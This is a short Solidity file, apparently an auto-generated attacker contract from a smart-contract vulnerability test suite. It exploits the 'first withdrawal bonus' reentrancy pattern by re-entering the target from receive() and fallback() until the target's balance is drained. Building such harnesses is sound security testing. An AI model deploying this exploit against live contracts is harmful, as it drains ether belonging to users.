// SPDX-License-Identifier: MIT
// Auto-generated Attacker for Reentrancy_bonus
// Pattern: bonus
pragma solidity ^0.8.20;

interface IReentrancy_bonus {
    function getFirstWithdrawalBonus() external;
    function getFirstWithdrawalBonus(address recipient) external;
}

contract Reentrancy_bonus_Attacker {
    IReentrancy_bonus public target;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IReentrancy_bonus(_target);
        maxAttacks = _maxAttacks;
    }

    function attack() external payable {
        attackCount = 0;
        target.getFirstWithdrawalBonus(address(this));
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance > 0 && attackCount < maxAttacks) {
            target.getFirstWithdrawalBonus(address(this));
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance > 0 && attackCount < maxAttacks) {
            target.getFirstWithdrawalBonus(address(this));
        }
    }
}
